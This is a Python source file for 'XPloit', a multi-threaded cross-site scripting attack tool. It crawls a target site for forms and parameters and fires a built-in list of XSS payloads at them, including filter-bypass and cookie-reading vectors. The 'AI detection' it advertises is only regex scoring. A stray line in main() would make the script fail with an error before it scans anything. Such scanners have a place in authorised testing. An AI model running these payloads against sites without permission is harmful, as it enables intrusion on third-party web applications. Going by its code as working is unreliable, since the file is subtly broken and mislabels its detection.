#!/usr/bin/env python3
"""
██╗  ██╗██████╗ ██╗      ██████╗ ██╗████████╗
╚██╗██╔╝██╔══██╗██║     ██╔═══██╗██║╚══██╔══╝
 ╚███╔╝ ██████╔╝██║     ██║   ██║██║   ██║   
 ██╔██╗ ██╔═══╝ ██║     ██║   ██║██║   ██║   
██╔╝ ██╗██║     ███████╗╚██████╔╝██║   ██║   
╚═╝  ╚═╝╚═╝     ╚══════╝ ╚═════╝ ╚═╝   ╚═╝   

XPloit - Advanced XSS Exploitation Framework
Version: 3.0.0
Author: Security Research Team
License: MIT
GitHub: github.com/yourusername/xploit

Description:
    AI-powered XSS vulnerability scanner with advanced 
    detection capabilities, custom payloads support,
    and comprehensive reporting features.
"""

import requests
import sys
import time
import os
import json
import re
import argparse
from datetime import datetime
from urllib.parse import urljoin, urlparse, parse_qs, urlencode, quote
from bs4 import BeautifulSoup
from concurrent.futures import ThreadPoolExecutor, as_completed
import warnings
warnings.filterwarnings('ignore', category=requests.packages.urllib3.exceptions.InsecureRequestWarning)

# Version Info
__version__ = "3.0.0"
__author__ = "Security Research Team"
__license__ = "MIT"

# ==================== COLOR CODES ====================
class Color:
    RED = '\033[91m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    BLUE = '\033[94m'
    MAGENTA = '\033[95m'
    CYAN = '\033[96m'
    WHITE = '\033[97m'
    GRAY = '\033[90m'
    BOLD = '\033[1m'
    UNDERLINE = '\033[4m'
    END = '\033[0m'
    
    @staticmethod
    def disable():
        Color.RED = ''
        Color.GREEN = ''
        Color.YELLOW = ''
        Color.BLUE = ''
        Color.MAGENTA = ''
        Color.CYAN = ''
        Color.WHITE = ''
        Color.GRAY = ''
        Color.BOLD = ''
        Color.UNDERLINE = ''
        Color.END = ''

# ==================== BANNER ====================
def print_banner():
    banner = f"""{Color.RED}
    ██╗  ██╗██████╗ ██╗      ██████╗ ██╗████████╗
    ╚██╗██╔╝██╔══██╗██║     ██╔═══██╗██║╚══██╔══╝
     ╚███╔╝ ██████╔╝██║     ██║   ██║██║   ██║   
     ██╔██╗ ██╔═══╝ ██║     ██║   ██║██║   ██║   
    ██╔╝ ██╗██║     ███████╗╚██████╔╝██║   ██║   
    ╚═╝  ╚═╝╚═╝     ╚══════╝ ╚═════╝ ╚═╝   ╚═╝   
    {Color.CYAN}{'='*56}
    {Color.BOLD}{Color.GREEN}  Advanced XSS Exploitation Framework v{__version__}{Color.END}
    {Color.CYAN}  AI Detection | Multi-Threading | Smart Analysis
    {Color.YELLOW}  Custom Payloads | Live Results | Export Reports
    {Color.CYAN}{'='*56}{Color.END}
    """
    print(banner)

# ==================== AI DETECTION ENGINE ====================
class AIDetectionEngine:
    """Advanced AI-based XSS pattern detection"""
    
    def __init__(self):
        self.patterns = {
            # High risk patterns
            r'<script[^>]*>.*?</script>': 40,
            r'javascript:': 35,
            r'onerror\s*=': 35,
            r'onload\s*=': 35,
            r'eval\(': 30,
            r'<iframe': 30,
            r'<svg[^>]*onload': 30,
            
            # Medium risk patterns
            r'alert\(': 20,
            r'prompt\(': 20,
            r'confirm\(': 20,
            r'document\.': 20,
            r'window\.': 20,
            r'<img[^>]*onerror': 25,
            
            # Low risk patterns
            r'<[a-z]+\s+on\w+': 15,
            r'expression\(': 15,
            r'vbscript:': 15,
        }
        
        self.contexts = {
            'html': ['<html', '<body', '<div', '<span'],
            'script': ['<script', 'javascript:'],
            'attribute': ['href=', 'src=', 'data='],
            'event': ['on'],
        }
    
    def analyze(self, payload, response_text):
        """Analyze payload reflection with AI scoring"""
        score = 0
        vulnerabilities = []
        
        # Check payload presence
        if payload not in response_text:
            return 0, []
        
        # Pattern matching
        for pattern, points in self.patterns.items():
            matches = re.findall(pattern, response_text, re.IGNORECASE | re.DOTALL)
            if matches:
                score += points
                vulnerabilities.append({
                    'pattern': pattern,
                    'matches': len(matches),
                    'risk': 'HIGH' if points >= 30 else 'MEDIUM' if points >= 20 else 'LOW'
                })
        
        # Context analysis
        for context_type, indicators in self.contexts.items():
            for indicator in indicators:
                if indicator.lower() in response_text.lower():
                    score += 5
        
        # Encoding detection
        if any(enc in response_text.lower() for enc in ['&lt;', '&gt;', '&#', '%3C', '%3E']):
            score -= 20  # Reduced score if encoded
        
        return min(score, 100), vulnerabilities

# ==================== PAYLOAD MANAGER ====================
class PayloadManager:
    """Manages XSS payloads from multiple sources"""
    
    DEFAULT_PAYLOADS = [
        # Basic XSS
        "<script>alert('XSS')</script>",
        "<script>alert(document.domain)</script>",
        "<script>alert(document.cookie)</script>",
        
        # Image-based
        "<img src=x onerror=alert('XSS')>",
        "<img src=x onerror=alert(document.domain)>",
        "<img/src='x'/onerror='alert(1)'>",
        
        # SVG-based
        "<svg/onload=alert('XSS')>",
        "<svg><script>alert('XSS')</script></svg>",
        "<svg onload=alert(1)>",
        
        # Event handlers
        "<body onload=alert('XSS')>",
        "<input onfocus=alert('XSS') autofocus>",
        "<select onfocus=alert('XSS') autofocus>",
        "<textarea onfocus=alert('XSS') autofocus>",
        "<details open ontoggle=alert('XSS')>",
        "<marquee onstart=alert('XSS')>",
        
        # JavaScript protocol
        "javascript:alert('XSS')",
        "javascript:alert(document.domain)",
        
        # iFrame-based
        "<iframe src=javascript:alert('XSS')>",
        "<iframe src='data:text/html,<script>alert(1)</script>'>",
        
        # Object/Embed
        "<embed src=javascript:alert('XSS')>",
        "<object data=javascript:alert('XSS')>",
        
        # Advanced vectors
        "<img src=x:alert(alt) onerror=eval(src) alt=XSS>",
        "<img src=x onerror=eval(atob('YWxlcnQoJ1hTUycp'))>",
        "<isindex type=image src=1 onerror=alert('XSS')>",
        
        # Filter bypass
        "<scr<script>ipt>alert('XSS')</scr</script>ipt>",
        "<<SCRIPT>alert('XSS');//<</SCRIPT>",
        "<IMG SRC=javascript:alert('XSS')>",
        "<IMG SRC=JaVaScRiPt:alert('XSS')>",
        
        # Context breaking
        "'>><marquee><h1>XSS</h1></marquee>",
        "\"><script>alert('XSS')</script>",
        "'-alert('XSS')-'",
        "'><script>alert(String.fromCharCode(88,83,83))</script>",
        
        # Encoded
        "%3Cscript%3Ealert('XSS')%3C/script%3E",
        "&#60;script&#62;alert('XSS')&#60;/script&#62;",
        
        # Modern HTML5
        "<video src=x onerror=alert('XSS')>",
        "<audio src=x onerror=alert('XSS')>",
        "<source src=x onerror=alert('XSS')>",
        
        # Form-based
        "<form action=javascript:alert('XSS')><input type=submit>",
        "<button formaction=javascript:alert('XSS')>Click</button>",
        
        # Link-based
        "<link rel=import href=data:text/html,<script>alert('XSS')</script>>",
        "<a href=javascript:alert('XSS')>Click</a>",
    ]
    
    def __init__(self, payload_file=None):
        self.payloads = []
        self.load_payloads(payload_file)
    
    def load_payloads(self, payload_file):
        """Load payloads from file or use defaults"""
        custom_count = 0
        
        if payload_file:
            try:
                with open(payload_file, 'r', encoding='utf-8') as f:
                    custom = [line.strip() for line in f if line.strip() and not line.startswith('#')]
                    custom_count = len(custom)
                    self.payloads.extend(custom)
                print(f"{Color.GREEN}[✓] Loaded {custom_count} custom payloads from {payload_file}{Color.END}")
            except FileNotFoundError:
                print(f"{Color.RED}[✗] Payload file not found: {payload_file}{Color.END}")
            except Exception as e:
                print(f"{Color.RED}[✗] Error loading payloads: {e}{Color.END}")
        
        self.payloads.extend(self.DEFAULT_PAYLOADS)
        default_count = len(self.DEFAULT_PAYLOADS)
        
        if not payload_file:
            print(f"{Color.YELLOW}[i] Using {default_count} default payloads{Color.END}")
        
        print(f"{Color.CYAN}[i] Total payloads ready: {len(self.payloads)}{Color.END}\n")
    
    def get_payloads(self):
        return self.payloads

# ==================== INPUT SCANNER ====================
class InputScanner:
    """Scans target for input points"""
    
    def __init__(self, session):
        self.session = session
    
    def scan(self, url):
        """Find all testable inputs on target"""
        print(f"{Color.BLUE}[→] Scanning target for input points...{Color.END}")
        inputs = []
        
        try:
            resp = self.session.get(url, timeout=10, verify=False)
            soup = BeautifulSoup(resp.text, 'html.parser')
            
            # Scan forms
            forms = self._scan_forms(soup, url)
            inputs.extend(forms)
            
            # Scan URL parameters
            url_params = self._scan_url_params(url)
            if url_params:
                inputs.append(url_params)
            
            # Scan input fields
            search_inputs = self._scan_search_inputs(soup, url)
            inputs.extend(search_inputs)
            
            # Scan links with parameters
            link_params = self._scan_links(soup, url)
            inputs.extend(link_params)
            
            print(f"{Color.GREEN}[✓] Found {len(inputs)} input points{Color.END}")
            self._print_input_summary(inputs)
            
            return inputs
            
        except Exception as e:
            print(f"{Color.RED}[✗] Error scanning: {e}{Color.END}")
            return []
    
    def _scan_forms(self, soup, base_url):
        """Scan HTML forms"""
        forms = []
        for form in soup.find_all('form'):
            action = form.get('action', '')
            method = form.get('method', 'get').lower()
            url = urljoin(base_url, action)
            
            params = {}
            for inp in form.find_all(['input', 'textarea', 'select']):
                name = inp.get('name')
                if name:
                    params[name] = 'TEST'
            
            if params:
                forms.append({
                    'url': url,
                    'method': method,
                    'params': params,
                    'type': 'FORM'
                })
        return forms
    
    def _scan_url_params(self, url):
        """Scan URL parameters"""
        parsed = urlparse(url)
        if parsed.query:
            params = parse_qs(parsed.query)
            return {
                'url': url.split('?')[0],
                'method': 'get',
                'params': {k: v[0] for k, v in params.items()},
                'type': 'URL'
            }
        return None
    
    def _scan_search_inputs(self, soup, base_url):
        """Scan search input fields"""
        inputs = []
        for inp in soup.find_all('input', {'type': ['text', 'search']}):
            name = inp.get('name')
            if name:
                inputs.append({
                    'url': base_url,
                    'method': 'get',
                    'params': {name: 'TEST'},
                    'type': 'SEARCH'
                })
        return inputs
    
    def _scan_links(self, soup, base_url):
        """Scan links with parameters"""
        links = []
        for link in soup.find_all('a', href=True):
            href = link.get('href')
            full_url = urljoin(base_url, href)
            parsed = urlparse(full_url)
            
            if parsed.query:
                params = parse_qs(parsed.query)
                links.append({
                    'url': full_url.split('?')[0],
                    'method': 'get',
                    'params': {k: v[0] for k, v in params.items()},
                    'type': 'LINK'
                })
        return links[:5]  # Limit to 5 links
    
    def _print_input_summary(self, inputs):
        """Print summary of found inputs"""
        types = {}
        for inp in inputs:
            t = inp['type']
            types[t] = types.get(t, 0) + 1
        
        print(f"{Color.CYAN}{'─'*50}{Color.END}")
        for itype, count in types.items():
            print(f"{Color.YELLOW}  {itype:<10} : {Color.WHITE}{count}{Color.END}")
        print(f"{Color.CYAN}{'─'*50}{Color.END}\n")

# ==================== MAIN SCANNER ====================
class XPloit:
    """Main XPloit scanner class"""
    
    def __init__(self, args):
        self.url = args.url
        self.threads = args.threads
        self.timeout = args.timeout
        self.delay = args.delay
        self.output = args.output
        self.verbose = args.verbose
        
        self.ai = AIDetectionEngine()
        self.payload_manager = PayloadManager(args.payloads)
        self.payloads = self.payload_manager.get_payloads()
        
        self.results = []
        self.tested = 0
        self.found = 0
        self.errors = 0
        self.start_time = None
        
        self.session = requests.Session()
        self.session.headers = {
            'User-Agent': args.user_agent,
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'gzip, deflate',
            'Connection': 'keep-alive',
        }
        
        if args.cookie:
            self.session.headers['Cookie'] = args.cookie
        
        if args.proxy:
            self.session.proxies = {
                'http': args.proxy,
                'https': args.proxy
            }
    
    def test_payload(self, target, payload):
        """Test single payload"""
        try:
            url = target['url']
            method = target['method']
            params = target['params'].copy()
            
            for param in params.keys():
                test_params = params.copy()
                test_params[param] = payload
                
                if method == 'get':
                    test_url = f"{url}?{urlencode(test_params)}"
                    resp = self.session.get(test_url, timeout=self.timeout, verify=False)
                else:
                    resp = self.session.post(url, data=test_params, timeout=self.timeout, verify=False)
                
                # AI detection
                score, vulns = self.ai.analyze(payload, resp.text)
                
                self.tested += 1
                
                if payload in resp.text and score > 30:
                    self.found += 1
                    result = {
                        'url': url,
                        'param': param,
                        'payload': payload,
                        'method': method.upper(),
                        'type': target['type'],
                        'ai_score': score,
                        'status': resp.status_code,
                        'vulnerabilities': vulns,
                        'timestamp': datetime.now().strftime('%Y-%m-%d %H:%M:%S')
                    }
                    self.results.append(result)
                    self.print_live_result(result)
                    return result
                
                if self.delay > 0:
                    time.sleep(self.delay)
                    
        except requests.exceptions.Timeout:
            self.errors += 1
            if self.verbose:
                print(f"{Color.GRAY}[TIMEOUT] {url}{Color.END}")
        except requests.exceptions.ConnectionError:
            self.errors += 1
            if self.verbose:
                print(f"{Color.GRAY}[CONNECTION ERROR] {url}{Color.END}")
        except Exception as e:
            self.errors += 1
            if self.verbose:
                print(f"{Color.GRAY}[ERROR] {str(e)}{Color.END}")
        
        return None
    
    def print_live_result(self, result):
        """Print vulnerability in real-time"""
        threat = self.get_threat_level(result['ai_score'])
        
        print(f"\n{Color.RED}{'═'*60}{Color.END}")
        print(f"{Color.BOLD}{Color.RED}[!] XSS VULNERABILITY DETECTED! {threat}{Color.END}")
        print(f"{Color.RED}{'═'*60}{Color.END}")
        print(f"{Color.GREEN}URL      : {Color.WHITE}{result['url']}{Color.END}")
        print(f"{Color.YELLOW}PARAM    : {Color.WHITE}{result['param']}{Color.END}")
        print(f"{Color.CYAN}METHOD   : {Color.WHITE}{result['method']}{Color.END}")
        print(f"{Color.MAGENTA}TYPE     : {Color.WHITE}{result['type']}{Color.END}")
        print(f"{Color.BLUE}STATUS   : {Color.WHITE}{result['status']}{Color.END}")
        print(f"{Color.GREEN}AI SCORE : {Color.WHITE}{result['ai_score']}/100{Color.END}")
        print(f"{Color.YELLOW}PAYLOAD  : {Color.WHITE}{result['payload'][:70]}{Color.END}")
        print(f"{Color.RED}{'═'*60}{Color.END}\n")
    
    def get_threat_level(self, score):
        """Get threat level indicator"""
        if score >= 80:
            return f"{Color.RED}[CRITICAL ⚠️]{Color.END}"
        elif score >= 60:
            return f"{Color.YELLOW}[HIGH ⚡]{Color.END}"
        elif score >= 40:
            return f"{Color.YELLOW}[MEDIUM ⚠]{Color.END}"
        else:
            return f"{Color.GREEN}[LOW ℹ️]{Color.END}"
    
    def print_progress(self, total):
        """Print scanning progress"""
        if total == 0:
            return
        
        progress = (self.tested / total) * 100
        bar_length = 40
        filled = int(bar_length * progress / 100)
        bar = f"{Color.GREEN}{'█' * filled}{Color.WHITE}{'░' * (bar_length - filled)}{Color.END}"
        
        elapsed = time.time() - self.start_time
        rate = self.tested / elapsed if elapsed > 0 else 0
        
        print(f"{Color.CYAN}[SCAN]{Color.END} {bar} {Color.WHITE}{progress:.1f}%{Color.END} | "
              f"Tested: {Color.BLUE}{self.tested}{Color.END} | "
              f"Found: {Color.GREEN}{self.found}{Color.END} | "
              f"Errors: {Color.RED}{self.errors}{Color.END} | "
              f"Rate: {Color.YELLOW}{rate:.1f}/s{Color.END}", end='\r')
    
    def scan(self):
        """Main scanning function"""
        print(f"{Color.BOLD}{Color.CYAN}[→] Starting XPloit scan...{Color.END}\n")
        self.start_time = time.time()
        
        # Scan for inputs
        scanner = InputScanner(self.session)
        inputs = scanner.scan(self.url)
        
        if not inputs:
            print(f"{Color.RED}[✗] No input points found. Exiting.{Color.END}")
            return
        
        total_tests = len(inputs) * len(self.payloads)
        print(f"{Color.BLUE}[→] Launching multi-threaded attack with {self.threads} threads...{Color.END}")
        print(f"{Color.YELLOW}[i] Total tests to run: {total_tests}{Color.END}\n")
        time.sleep(1)
        
        # Run tests
        with ThreadPoolExecutor(max_workers=self.threads) as executor:
            futures = []
            for target in inputs:
                for payload in self.payloads:
                    futures.append(executor.submit(self.test_payload, target, payload))
            
            for future in as_completed(futures):
                future.result()
                self.print_progress(total_tests)
        
        print(f"\n\n")
        self.print_summary()
        
        if self.output:
            self.save_report()
    
    def print_summary(self):
        """Print final summary"""
        elapsed = time.time() - self.start_time
        
        print(f"{Color.BOLD}{Color.CYAN}╔══════════════════════════════════════════════════════════╗{Color.END}")
        print(f"{Color.BOLD}{Color.CYAN}║           SCAN COMPLETE - FINAL REPORT                   ║{Color.END}")
        print(f"{Color.BOLD}{Color.CYAN}╚══════════════════════════════════════════════════════════╝{Color.END}\n")
        
        print(f"{Color.WHITE}Target          : {Color.GREEN}{self.url}{Color.END}")
        print(f"{Color.WHITE}Payloads        : {Color.YELLOW}{len(self.payloads)}{Color.END}")
        print(f"{Color.WHITE}Tests Run       : {Color.BLUE}{self.tested}{Color.END}")
        print(f"{Color.WHITE}Time Elapsed    : {Color.CYAN}{elapsed:.2f}s{Color.END}")
        print(f"{Color.WHITE}Vulnerabilities : {Color.RED if self.found > 0 else Color.GREEN}{self.found}{Color.END}")
        print(f"{Color.WHITE}Errors          : {Color.RED if self.errors > 0 else Color.GREEN}{self.errors}{Color.END}\n")
        
        if self.results:
            print(f"{Color.RED}[!] VULNERABILITIES FOUND:{Color.END}\n")
            for i, vuln in enumerate(self.results, 1):
                threat = self.get_threat_level(vuln['ai_score'])
                print(f"{Color.YELLOW}[{i}]{Color.END} {vuln['url']} → {Color.CYAN}{vuln['param']}{Color.END} {threat}")
            
            print(f"\n{Color.YELLOW}[i] Manual verification recommended!{Color.END}")
            print(f"{Color.YELLOW}[i] Test these payloads in a browser for confirmation.{Color.END}")
        else:
            print(f"{Color.GREEN}[✓] No XSS vulnerabilities detected on target!{Color.END}")
        
        print(f"\n{Color.CYAN}{'═'*60}{Color.END}\n")
    
    def save_report(self):
        """Save comprehensive report"""
        try:
            # Text report
            with open(self.output, 'w', encoding='utf-8') as f:
                f.write("=" * 70 + "\n")
                f.write("XPloit - Advanced XSS Vulnerability Report\n")
                f.write("=" * 70 + "\n\n")
                f.write(f"Target: {self.url}\n")
                f.write(f"Scan Date: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
                f.write(f"Total Tests: {self.tested}\n")
                f.write(f"Vulnerabilities Found: {len(self.results)}\n")
                f.write(f"Errors: {self.errors}\n\n")
                
                f.write("=" * 70 + "\n")
                f.write("VULNERABILITIES\n")
                f.write("=" * 70 + "\n\n")
                
                for i, vuln in enumerate(self.results, 1):
                    f.write(f"[{i}] VULNERABILITY\n")
                    f.write(f"  URL: {vuln['url']}\n")
                    f.write(f"  Parameter: {vuln['param']}\n")
                    f.write(f"  Method: {vuln['method']}\n")
                    f.write(f"  Type: {vuln['type']}\n")
                    f.write(f"  AI Score: {vuln['ai_score']}/100\n")
                    f.write(f"  HTTP Status: {vuln['status']}\n")
                    f.write(f"  Timestamp: {vuln['timestamp']}\n")
                    f.write(f"  Payload: {vuln['payload']}\n\n")
            
            print(f"{Color.GREEN}[✓] Report saved: {self.output}{Color.END}")
            
            # JSON report
            json_file = self.output.replace('.txt', '.json')
            with open(json_file, 'w', encoding='utf-8') as f:
                json.dump({
                    'target': self.url,
                    'scan_date': datetime.now().isoformat(),
                    'total_tests': self.tested,
                    'vulnerabilities_found': len(self.results),
                    'errors': self.errors,
                    'results': self.results
                }, f, indent=2)
            
            print(f"{Color.GREEN}[✓] JSON report saved: {json_file}{Color.END}")
            
        except Exception as e:
            print(f"{Color.RED}[✗] Save error: {e}{Color.END}")

# ==================== CLI PARSER ====================
def parse_args():
    parser = argparse.ArgumentParser(
        description='XPloit - Advanced XSS Exploitation Framework',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  python3 xploit.py -u https://target.com
  python3 xploit.py -u https://target.com -p payloads.txt -o report.txt
  python3 xploit.py -u https://target.com -t 20 --timeout 15
  python3 xploit.py -u https://target.com --cookie "session=abc123"
  python3 xploit.py -u https://target.com --proxy http://127.0.0.1:8080

GitHub: https://github.com/yourusername/xploit
        """
    )
    
    parser.add_argument('-u', '--url', required=True, help='Target URL to scan')
    parser.add_argument('-p', '--payloads', help='Custom payloads file')
    parser.add_argument('-o', '--output', help='Output report file')
    parser.add_argument('-t', '--threads', type=int, default=10, help='Number of threads (default: 10)')
    parser.add_argument('--timeout', type=int, default=10, help='Request timeout in seconds (default: 10)')
    parser.add_argument('--delay', type=float, default=0, help='Delay between requests (default: 0)')
    parser.add_argument('--cookie', help='Cookie header for authenticated scanning')
    parser.add_argument('--user-agent', default='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36', help='Custom User-Agent')
    parser.add_argument('--proxy', help='Proxy URL (e.g., http://127.0.0.1:8080)')
    parser.add_argument('-v', '--verbose', action='store_true', help='Verbose output')
    parser.add_argument('--no-color', action='store_true', help='Disable colored output')
    parser.add_argument('--version', action='version', version=f'XPloit v{__version__}')
    
    return parser.parse_args()

# ==================== MAIN ====================
def main():
    args = parse_args()
    
    # Disable colors if requested
    if args.no_color:
        Color.disable()
    
    # Print banner
    print_banner()
    
    # Validate URL
    if not args.url.startswith(('http://', 'https://')):
        print(f"{Color.RED}[✗] Invalid URL. Must start with http:// or https://{Color.END}")
        sys.exit(1)
    
    # Initialize scanner
    scanner = XPloit(args)
    s
    try:
        scanner.scan()
    except KeyboardInterrupt:
        print(f"\n\n{Color.YELLOW}[!] Scan interrupted by user{Color.END}")
        print(f"{Color.CYAN}[i] Results so far: {scanner.found} vulnerabilities found{Color.END}")
        if scanner.output:
            scanner.save_report()
        sys.exit(0)
    except Exception as e:
        print(f"\n{Color.RED}[✗] Fatal error: {e}{Color.END}")
        sys.exit(1)

if __name__ == "__main__":
    main()